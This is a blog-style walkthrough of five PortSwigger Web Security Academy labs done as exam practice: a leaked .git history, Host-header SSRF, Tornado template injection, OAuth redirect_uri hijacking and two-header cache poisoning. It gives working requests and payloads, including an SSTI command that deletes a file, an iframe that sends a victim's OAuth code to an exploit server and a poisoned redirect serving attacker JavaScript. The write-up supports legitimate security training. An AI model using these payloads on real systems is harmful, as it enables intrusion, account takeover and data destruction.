---
layout: post
title: "The One No Scanner Names: Five Cold Rolls and a Directory Nobody Links To"
date: 2026-12-01
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, information-disclosure, ssrf, host-header, ssti, oauth, web-cache-poisoning, identification]
excerpt: "Five more cold rolls on PortSwigger's real Mystery Lab. Four of them a tool named or I recognized on sight — the Scanner's Collaborator hit, Param Miner's unkeyed header, a template context I'd met before. But the one that took longest and taught the most was the one no scanner has a signature for: a minimal page with a single email form that was pure decoy, and the real bug sitting in a `.git` directory the site never links to, committed and then 'deleted' by someone who thought deleted meant gone."
lang: en
page_id: the-one-no-scanner-names
permalink: /posts/the-one-no-scanner-names/
---

One login and one "update email" form. That was the entire page. I spent longer than I'll admit poking at that email field — swapping the address to another user's, stripping the CSRF token, firing an XSS payload into it — because when a lab hands you exactly one thing to touch, you quietly decide that thing *must* be the bug. It wasn't. The email form was a decoy, and the real vulnerability wasn't on the page at all. It was in a directory the site never links to, committed by someone and then "deleted" in the next commit by someone who thought *deleted* meant *gone*. That gap — between the one surface the UI shows you and the surfaces nobody advertises — is this whole post.

This is the third cold session on PortSwigger's actual [Mystery Lab]({% post_url 2026-11-29-first-real-mystery-lab %}): no step filter, no topic hint, objective hidden on load, random across every stage. Five rolls. The [first run]({% post_url 2026-11-29-first-real-mystery-lab %}) was about naming the *stage* with nobody telling me; the [second]({% post_url 2026-11-30-the-scanner-named-it %}) was about how, once the Scanner reliably names the stage, the skill moves down to the variant. This one sharpened a third thing, and it's slightly humbling: four of these five were named fast — by the Scanner, by Param Miner, or on sight because I'd met the pattern before — and the one that actually tested me was the one *no tool has a signature for*. The whole session lived in the contrast between those two kinds of identification.

## Scoreboard

| # | Lab | Stage | Interactive? | Named by | The cold read |
|---|---|---|---|---|---|
| 1 | Information disclosure in version-control history (`.git` exposed) | 1 | No | Me — a hunch, no tool touched it | One login, one email form → I forced the form to be the bug; it wasn't on the page at all |
| 2 | Routing-based SSRF via `Host` header | 1 | No | Scanner (out-of-band, Collaborator) | A bare `Host` header *was* the attack surface |
| 3 | SSTI in code context (Tornado) | 3 | No | On sight (the profile feature named it) | `user.name` was editable → the display preference ate it as a template object |
| 4 | OAuth account hijacking via `redirect_uri` | 2 | Yes | On sight (the OAuth dance) | Change `redirect_uri`, get no error → it just redirects wherever I point it |
| 5 | Web cache poisoning with multiple headers | 1 | Yes | Param Miner (unkeyed `X-Forwarded-Scheme`) | One header triggers a redirect, a second one aims it |

Three of these five end the same way — logged in as the administrator, deleting `carlos` from an admin panel — reached through three completely different footholds. Hold that thought; it's the second thread of the post.

## The session

### Roll 1 — The directory nobody links to (information disclosure in version-control history)

Here's the honest version: I got stuck. The page had a login and a single "update email" function, and that was *it* — no product catalogue to fuzz, no comment field, no search box. So I did what minimal surface makes you do: I decided the email form was the lab and threw everything at it. Change someone else's email, drop the CSRF token to test for CSRF, inject `"><script>` to test for stored XSS. Nothing. The form worked exactly as designed, which is the most frustrating response a form can give you, because "it works" and "there's no bug here" look identical from the outside.

Then the reframe — and it's the reframe worth internalizing, not the payload. **Minimal surface doesn't mean the bug is in the one thing you can see. It usually means the bug is in something you *can't* see.** The visible UI is not the attack surface; it's the part of the attack surface the developers chose to show you. So I stopped interrogating the form and started asking what's deployed next to it that the UI never links to. The first guess cost one request:

```bash
curl -s https://TARGET.web-security-academy.net/.git/HEAD
# ref: refs/heads/master   ← the whole diagnosis
```

A `.git` directory, served raw over HTTP. That one response is the lab. If the `.git` folder is web-accessible, the entire repository is — every commit, every file, every *deleted* file, because deleting something in a later commit doesn't remove it from history. I pulled the whole thing down:

```bash
wget -r https://TARGET.web-security-academy.net/.git/
```

Then opened the working copy in **git-cola** and walked the history. And there it was, in a commit that an earlier commit had "cleaned up": an administrator password, removed from the current tree but sitting permanently in the diff.

```
admin password: npprh26n0zydivhb91lr
```

Log in as `administrator` with that, hit the admin panel, delete `carlos`. **Stage 1, non-interactive.** No victim, no exploit server — just credentials that someone committed and thought they'd erased. And no tool, either: nothing flagged this, nothing suggested it. The idea to go looking for `.git` was mine — the one move in the whole session that came from my own head and not from a scanner panel. The small, genuine satisfaction here wasn't the exploit, which is trivial; it was the moment *my own* hunch paid off, after twenty minutes of beating on a form that was never the target. That's the feeling the whole session hinged on, and it came from *abandoning* the obvious surface, not conquering it.

The exam lesson is sharp and it's the one no scanner teaches you, because **no scanner has a reliable signature for "someone committed a secret and deleted it."** A Burp active scan on that page finds nothing, because the vulnerability isn't a sink that responds to a payload — it's a file that exists at a path you have to *guess*. The counter-skill is a short mental checklist of invisible surfaces you probe by hand the moment the visible surface runs dry: `/.git/`, `/.svn/`, `/.DS_Store`, backup files (`.bak`, `~`, `.old`, `.swp`), `robots.txt`, `/sitemap.xml`, source maps (`.js.map`). None of them are linked; all of them leak. When a Stage 1 lab gives you almost nothing to click, that emptiness *is* the hint.

### Roll 2 — The header is the attack surface (routing-based SSRF via `Host`)

Another sparse page, but this time I went to the Scanner first instead of flailing. A full active scan on `GET /` came back with an out-of-band finding:

> **External service interaction (HTTP)** — on `/product`, confirmed by a Collaborator hit.

The confirmation is the whole point of going out-of-band: I set the `Host` header to my Collaborator domain and the server *actually made a request to it*.

```http
GET / HTTP/1.1
Host: COLLAB-ID.oastify.com
```

My Collaborator logged the inbound request, which proves something specific and dangerous: a front-end in front of the app is routing requests **based on the `Host` header, without validating it.** This is not the SSRF everyone pictures — there's no `?url=` parameter, no application feature that fetches a link. The SSRF primitive is the *infrastructure*: the reverse proxy is behaving as an open proxy into the internal network, and the `Host` header — the most ignored header in the request — is the entire attack surface. That's the identification tell to carry into the exam: **a `Host` header that produces an out-of-band interaction is routing-based SSRF**, and it means the front-end will connect wherever you tell it.

Where to point it? An admin panel that only exists on the internal network, in the private range `192.168.0.0/24`. I didn't know the last octet, so I let Intruder find it — `Host: 192.168.0.1` through `192.168.0.255`, watching for the one that returns a `200` with admin content:

```
192.168.0.15  →  200, admin interface
```

Then the kill shot. I keep `Host: 192.168.0.15` (so the front-end routes me to the internal panel) but change the request line to the panel's delete endpoint — because routing is decided by `Host`, while the path is forwarded verbatim to the internal box:

```http
POST /admin/delete HTTP/2
Host: 192.168.0.15
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

csrf=6gRD7FBPSVxqIgZNhNIIErVxAh2fobTu&username=carlos
```

**Stage 1, non-interactive.** One rabbit hole worth flagging: the internal panel has its *own* CSRF protection, so you have to `GET` the panel first, lift the `csrf` token from its response, and include it in the delete. Forget that and you get a `400`, and the easy wrong conclusion is "I found the wrong IP" when the IP was right all along. The token isn't the bug — it's a step inside exploiting the bug.

### Roll 3 — The feature named the bug (SSTI in code context)

Credentials worked this time, so the bug was behind the login. The tell wasn't a scan — it was a feature. On my own account page I could edit `user.name`, and there was a display preference that controlled whether comments showed my username or my full name. The moment I saw a user-controlled value being *referenced by name* into a rendered template, I stopped reasoning and ran the one probe that settles it:

```
blog-post-author-display=user.name}}{% raw %}{{7*7}}{% endraw %}&csrf=...
```

The comment rendered `49`. Not `7*7`, not `{% raw %}{{7*7}}{% endraw %}` — the *result*. The server evaluated my input, so it's **server-side template injection**. And the `}}` at the front of my payload is the detail that names the exact variant: my value doesn't land in free text, it lands *inside an existing template expression* like `{% raw %}{{ user.name }}{% endraw %}`. That's **code context** — I don't open the braces, I have to *close* the ones already there (`user.name}}`) before my own expression will parse. The `}}{% raw %}{{7*7}}{% endraw %}→49` test is the universal SSTI probe, but in code context the raw `{% raw %}{{7*7}}{% endraw %}` alone does nothing; if it won't fire, break out of the surrounding context before you write off the vuln.

The engine fell out of the exploit syntax. This payload:

```
blog-post-author-display=user.name}}{% raw %}{% import os %}{% endraw %}{% raw %}{{os.system('rm /home/carlos/morale.txt')}}{% endraw %}
```

is **Tornado** (Python) — `{% raw %}{% import os %}{% endraw %}` is its statement syntax, and no other common engine imports a module that way. So the identification is two layered reads: `}}→49` says *SSTI in code context*, and `{% raw %}{% import %}{% endraw %}` says *Tornado*, and the second read is what picks the RCE payload. One request, `morale.txt` gone. **Stage 3, non-interactive** — recognized on sight because the finite pool keeps handing me contexts I've already met.

### Roll 4 — Change one parameter, get no error (OAuth account hijacking via `redirect_uri`)

This one announced its family before I'd tested anything: a login flow that bounces through a separate authorization server, with `client_id`, `redirect_uri`, `response_type`, `scope` in the query string. That dance is **OAuth**, and OAuth is a category you identify instantly and then have to narrow, because the family is wide. I narrowed it with a single edit: I changed `redirect_uri` to a domain that wasn't the client's, and the authorization server **didn't error — it redirected there anyway.** That non-error is the finding. An authorization server that accepts an arbitrary `redirect_uri` will deliver the victim's authorization `code` to whatever URL I name.

The real `/auth` request told me the rest:

```http
GET /auth?client_id=f1jo7rhoyxa9szm3i7zgd&redirect_uri=https://CLIENT/oauth-callback&response_type=code&scope=openid%20profile%20email
Host: oauth-SERVER-ID.oauth-server.net
```

`response_type=code` → this is the authorization-code flow, and the `code` is what I'm stealing. The delivery is an `<iframe>` hosted on the exploit server, with the one parameter changed — `redirect_uri` pointed at *me*:

```html
<iframe src="https://oauth-SERVER-ID.oauth-server.net/auth?client_id=f1jo7rhoyxa9szm3i7zgd&redirect_uri=https://EXPLOIT-ID.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>
```

The victim — already logged in to the OAuth provider — loads the page, the iframe silently fires the flow, the provider mints a `code`, and because `redirect_uri` isn't validated it sends that `code` to my exploit server's **access log** instead of the real client. I read it out of the log and replay it once against the legitimate callback:

```
https://CLIENT.web-security-academy.net/oauth-callback?code=awbuM1f2e3uUR0QQFqfvUCwswWJog2ovvuvr_7FtqQt
```

That completes the flow *as the victim* — I'm logged in as the admin, and I delete `carlos`. **Stage 2, interactive.** Two things that silently fail the lab: an authorization `code` is single-use, so if you test it yourself before the victim bites, or replay it twice, it's burned — deliver, grab a *fresh* code from the log, use it once; and the `redirect_uri` in the iframe must match the one you replay with, down to the trailing slash.

### Roll 5 — One header triggers, a second one aims (web cache poisoning with multiple headers)

The last roll had a cache in front of it — `X-Cache`, `Age`, and `Cache-Control` headers on responses — which puts you on web-cache-poisoning footing: the question becomes *is there an unkeyed input I can reflect into a cached response?* I let **Param Miner** do the header hunt rather than guess by hand:

```
Identified parameter: x-forwarded-scheme
```

One unkeyed header, and on its own it looked like half a bug — until I tested what it *does*. Setting `X-Forwarded-Scheme` to anything that isn't `https` makes the app assume you're on plain HTTP and issue a redirect to the HTTPS version — and that redirect rebuilds the URL using a *second* header, `X-Forwarded-Host`, for the destination:

```http
GET /?cb=123 HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: example.com
X-Forwarded-Scheme: nothttps
```

```http
HTTP/2 302 Found
Location: https://example.com/?cb=123
Cache-Control: max-age=30
X-Cache: miss
```

That's the whole primitive, and it's a *two-header* bug: `X-Forwarded-Scheme` **triggers** the redirect, `X-Forwarded-Host` **aims** it. And the response is cacheable (`X-Cache`, `max-age=30`), so I can make the cache serve my redirect to everyone.

Here's where I nearly solved the wrong thing — and it's the exam trap worth the whole roll. My first poison targeted `GET /`, the home page itself. It cached beautifully (`X-Cache: hit`), and it was useless: redirecting a *top-level page navigation* to my exploit server just sends the victim to my site — no code runs in the target's origin, no cookie stolen, lab unsolved. The fix is to poison the **script the home page imports**, not the page. Redirecting a page navigation is a redirect; redirecting a `<script src>` fetch is an *XSS*, because the browser then downloads and executes my JavaScript in the target's origin. So I pointed the poison at `/resources/js/tracking.js`:

```http
GET /resources/js/tracking.js HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: EXPLOIT-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
```

```http
HTTP/2 302 Found
Location: https://EXPLOIT-ID.exploit-server.net/resources/js/tracking.js
X-Cache: hit
```

With `alert(document.cookie)` hosted at that exact path on the exploit server (served as `application/javascript`, or the browser fetches it and refuses to run it), the chain closes: victim loads the home page → browser requests `tracking.js` → gets the cached `302` → executes my script in the target origin. **Stage 1, interactive.** The rabbit hole beyond the page-vs-script mistake is the clock: `max-age=30` means the poison dies in thirty seconds, so you re-poison the resource, confirm `X-Cache: hit`, and deliver to the victim *immediately* — a stale cache is the silent reason a "working" poison does nothing.

## The pattern

Last session's lesson was that once the Scanner names the stage, the skill moves down to the variant. This session added the layer under *that*: **some bugs have no signature for any tool to name, and those are the ones that separate a scanner operator from a practitioner.** Four of these five were named fast — the Scanner's Collaborator hit (Roll 2), a feature that advertised its own template object (Roll 3), the unmistakable OAuth dance (Roll 4), Param Miner's unkeyed header (Roll 5). The fifth — Roll 1, the `.git` leak — was the one that stuck me for twenty minutes, and no active scan, no Param Miner run, no Collaborator probe would ever have found it, because it isn't a sink that answers a payload. It's a *file at a path you have to think to ask for*. The tool-named bugs taught me reps; the un-nameable one taught me the actual lesson.

The second thread is a quieter observation that only shows up when you see five rolls side by side: **three of the five ended at the same place — administrator, deleting `carlos` — reached by three unrelated roads.** Roll 1 got there with credentials pulled from git history. Roll 2 got there by routing a request to an internal admin panel through the `Host` header. Roll 4 got there by stealing a victim's OAuth code. Same destination, three footholds that share nothing. That's a useful reframe for the exam: the objective ("become admin and delete the user") is fixed and boring; the *route* is the entire variety, and you should be cataloguing routes, not objectives.

The third thread is about the trap that showed up twice in different clothes: **the obvious surface is a decoy.** In Roll 1 the obvious surface was the email form, and the bug was in a directory the UI never links to. In Roll 5 the obvious target was the home page, and the exploit only worked when I poisoned the script it imports instead. Both times the first instinct pointed one layer too shallow, and both times the fix was the same move — ask what sits *next to* or *underneath* the thing the page is showing you.

## Exam and field

**The identification tells, fastest first.** A Stage 1 page with almost nothing to click is not a dead end — the emptiness is the hint, and the move is a by-hand sweep of invisible surfaces: `/.git/`, `/.svn/`, backups (`.bak`/`~`/`.old`), source maps, `robots.txt`. A `Host` header that produces an out-of-band hit is routing-based SSRF; point it at `192.168.0.0/24` and let Intruder find the internal panel. A user-controlled value referenced *by name* into a rendered template is SSTI — prove it with `}}{% raw %}{{7*7}}{% endraw %}` (the `}}` matters, because code context means you break out first), then read the engine off the exploit syntax (`{% raw %}{% import %}{% endraw %}` is Tornado). An OAuth flow where changing `redirect_uri` draws no error is account hijacking — steal the `code` from the exploit-server log, replay it once. And a cache with an unkeyed `X-Forwarded-Scheme` is the two-header poisoning variant: one header triggers the redirect, the other aims it.

**No tool has a signature for a committed secret.** This is the exam point I'd underline. Burp's Scanner finds sinks — things that respond differently to a payload. It does not find a password someone committed and deleted, a `.git` folder left world-readable, a backup file at a guessable name, because none of those answer a probe. When the Scanner comes back empty on a sparse Stage 1 lab, that's not "no bug" — it's "the bug isn't a sink," and the next move is content discovery by hand, not a bigger scan.

**Interactive vs not.** Three of these five were non-interactive — the `.git` leak, the routing SSRF, the SSTI — which is the profile you want under the clock, because nothing waits on a victim. The two that needed a victim (OAuth, cache poisoning) both have a freshness trap: a single-use `code` and a 30-second cache. For both, the discipline is the same — set everything up, confirm the primitive is live *right now*, then deliver, because a stale artifact makes a correct exploit look broken.

**Catalogue routes, not objectives.** Three rolls deleted `carlos` as admin through three unrelated footholds. The exam's objectives repeat; the footholds are the variety. Study the roads in.

## What comes next

Last run I said the next metric was "once the Scanner names the category, how cleanly do I own the variant?" This session answered that for four of five — and then handed me a fifth the Scanner never names at all, which points at the real gap. So the next sessions deliberately hunt the *un-scannable* Stage 1 labs: information disclosure, the ones where the win is content discovery and reading what's exposed, not weaponizing a sink. I want the by-hand invisible-surface sweep to be as automatic as the `}}{% raw %}{{7*7}}{% endraw %}` reflex already is — the move I reach for the instant a page gives me nothing, instead of twenty minutes into beating on the one form it does. When "the Scanner found nothing" triggers a methodical hunt instead of a shrug, I book the exam.

## Takeaways

- Minimal attack surface usually means the bug is in something you *can't* see, not the one thing you can — when a sparse page runs dry, sweep invisible surfaces by hand (`/.git/`, `/.svn/`, backups, source maps) before concluding there's no bug.
- No scanner has a signature for a committed-then-deleted secret: `.git` served over HTTP exposes the whole history, and `wget -r` + a git client reads passwords out of commits someone thought they'd erased.
- Routing-based SSRF has no `?url=` parameter — the `Host` header is the attack surface; an out-of-band hit confirms it, and the internal admin panel is usually one Intruder sweep of `192.168.0.0/24` away (don't forget to lift its CSRF token).
- Web cache poisoning can need two headers working together — one to trigger a redirect, one to aim it — and the poison belongs on the imported *script*, not the page: redirecting a navigation is harmless, redirecting a `<script src>` is XSS.
- Three rolls reached "admin, delete carlos" by three unrelated footholds (git creds, Host-header SSRF, stolen OAuth code): the exam's objectives repeat, so catalogue the routes in, not the destinations.

## Useful references

- [PortSwigger Web Security Academy: Information disclosure](https://portswigger.net/web-security/information-disclosure) · [SSRF](https://portswigger.net/web-security/ssrf) · [Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) · [OAuth authentication](https://portswigger.net/web-security/oauth) · [Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [PortSwigger: Information disclosure in version control history](https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history) · [Routing-based SSRF](https://portswigger.net/web-security/ssrf/lab-routing-based-ssrf) · [SSTI in code context](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-code-context) · [OAuth account hijacking via redirect_uri](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri) · [Web cache poisoning with multiple headers](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers)
- [The second cold run — the Scanner named it]({% post_url 2026-11-30-the-scanner-named-it %}) · [The first real Mystery Lab run]({% post_url 2026-11-29-first-real-mystery-lab %}) · [The wheel starts repeating]({% post_url 2026-11-19-the-wheel-starts-repeating %}) · [Mystery Pool — the filtered tool I trained on first]({% post_url 2026-10-04-mystery-pool %})
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [My BSCP exam notes](https://github.com/matteo-brandolino/bscp-exam-notes)

*All techniques shown were performed on an isolated lab environment (PortSwigger's Web Security Academy). Running these attacks against systems you don't own or have written authorization to test is illegal in most jurisdictions.*
